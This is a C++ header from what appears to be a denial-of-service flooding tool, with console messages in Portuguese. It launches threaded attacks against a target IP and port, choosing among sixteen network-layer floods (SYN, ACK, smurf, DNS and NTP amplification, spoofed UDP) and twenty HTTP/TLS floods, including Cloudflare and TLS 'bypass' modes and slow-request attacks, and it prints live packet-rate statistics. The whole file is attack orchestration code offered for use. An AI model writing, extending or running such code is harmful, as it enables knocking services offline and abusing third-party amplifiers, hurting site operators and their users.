#pragma once
#include "l3l4.hpp"
#include "l7.hpp"
#include "tls.hpp"
#include <thread>
#include <vector>
#include <atomic>
#include <cstdio>
#include <csignal>
#include <chrono>

inline std::atomic<long long> g_packets{0};
inline std::atomic<long long> g_bytes{0};
inline std::atomic<bool> g_running{true};

inline void sig_handler(int) { g_running = false; }

inline void stats_thread() {
    using namespace std::chrono;
    long long last_pkt = 0, last_bytes = 0;
    auto last = steady_clock::now();
    while (g_running) {
        std::this_thread::sleep_for(milliseconds(1000));
        auto now = steady_clock::now();
        double dt = duration_cast<milliseconds>(now - last).count() / 1000.0;
        last = now;
        long long pkt = g_packets.load();
        long long byt = g_bytes.load();
        long long dpkt = pkt - last_pkt;
        long long dbyt = byt - last_bytes;
        last_pkt = pkt; last_bytes = byt;
        double pps = dpkt / dt;
        double mbps = (dbyt * 8.0 / 1e6) / dt;
        printf("\033[1;36m[STATS]\033[0m pacotes=%lld  bytes=%lld  \033[1;33mpps=%.0f  Mbps=%.2f\033[0m\n",
               pkt, byt, pps, mbps);
    }
}

inline void run_l3l4(const std::string& ip, int port, int time_sec,
                     long long rps, int method, int threads)
{
    std::signal(SIGINT, sig_handler);
    std::vector<std::thread> pool;
    pool.reserve(threads);
    for (int i = 0; i < threads; i++) {
        pool.emplace_back([&, i]() {
            if (!g_running) return;
            switch (method) {
                case 1: icmp_flood(ip, time_sec, rps, i); break;
                case 2: icmp_smurf(ip, time_sec, rps, i); break;
                case 3: udp_flood(ip, port, time_sec, rps, i); break;
                case 4: tcp_syn_flood(ip, port, time_sec, rps, i); break;
                case 5: tcp_ack_flood(ip, port, time_sec, rps, i); break;
                case 6: tcp_rst_flood(ip, port, time_sec, rps, i); break;
                case 7: tcp_xmas_flood(ip, port, time_sec, rps, i); break;
                case 8: tcp_null_flood(ip, port, time_sec, rps, i); break;
                case 9: tcp_fin_flood(ip, port, time_sec, rps, i); break;
                case 10: tcp_psh_flood(ip, port, time_sec, rps, i); break;
                case 11: tcp_syn_frag(ip, port, time_sec, rps, i); break;
                case 12: udp_bypass(ip, port, time_sec, rps, i); break;
                case 13: udp_amp_dns(ip, port, time_sec, rps, i); break;
                case 14: udp_amp_ntp(ip, port, time_sec, rps, i); break;
                case 15: udp_raw_spoof(ip, port, time_sec, rps, i); break;
                case 16: tcp_connect_flood(ip, port, time_sec, rps, i); break;
            }
        });
    }
    std::thread stats(stats_thread);
    printf("\033[1;32m[+] L3+L4 flood — %s:%d | %ds | %d threads | rps=%lld\033[0m\n",
           ip.c_str(), port, time_sec, threads, rps);
    printf("\033[1;32m[+] Ctrl+C interrompe\033[0m\n\n");
    for (auto& t : pool) t.join();
    g_running = false;
    stats.join();
    printf("\n\033[1;32m[+] finalizado. total: %lld pacotes / %lld bytes\033[0m\n",
           g_packets.load(), g_bytes.load());
}

inline void run_l7(const std::string& ip, int port, int time_sec,
                   long long rps, int method, int threads, const std::string& path)
{
    std::signal(SIGINT, sig_handler);
    std::vector<std::thread> pool;
    pool.reserve(threads);
    for (int i = 0; i < threads; i++) {
        pool.emplace_back([&, i]() {
            if (!g_running) return;
            switch (method) {
                case 1: http_get(ip, port, time_sec, rps, i, path); break;
                case 2: http_post(ip, port, time_sec, rps, i, path); break;
                case 3: http_mix(ip, port, time_sec, rps, i, path); break;
                case 4: http_bypass(ip, port, time_sec, rps, i, path); break;
                case 5: http_slow(ip, port, time_sec, rps, i, path); break;
                case 6: http_keepalive(ip, port, time_sec, rps, i, path); break;
                case 7: http_pipeline(ip, port, time_sec, rps, i, path); break;
                case 8: http_range(ip, port, time_sec, rps, i, path); break;
                case 9: http_head(ip, port, time_sec, rps, i, path); break;
                case 10: http_random(ip, port, time_sec, rps, i, path); break;
                case 11: https_get(ip, port, time_sec, rps, i, path); break;
                case 12: https_post(ip, port, time_sec, rps, i, path); break;
                case 13: tls_bypass(ip, port, time_sec, rps, i, path); break;
                case 14: cf_bypass(ip, port, time_sec, rps, i, path); break;
                case 15: tls_random(ip, port, time_sec, rps, i, path); break;
                case 16: http_chunked(ip, port, time_sec, rps, i, path); break;
                case 17: http_json(ip, port, time_sec, rps, i, path); break;
                case 18: http_multipart(ip, port, time_sec, rps, i, path); break;
                case 19: http_cookie(ip, port, time_sec, rps, i, path); break;
                case 20: http_ws(ip, port, time_sec, rps, i, path); break;
            }
        });
    }
    std::thread stats(stats_thread);
    printf("\033[1;32m[+] L7 flood — %s:%d | %ds | %d threads | rps=%lld\033[0m\n",
           ip.c_str(), port, time_sec, threads, rps);
    printf("\033[1;32m[+] Ctrl+C interrompe\033[0m\n\n");
    for (auto& t : pool) t.join();
    g_running = false;
    stats.join();
    printf("\n\033[1;32m[+] finalizado. total: %lld requests\033[0m\n", g_packets.load());
}
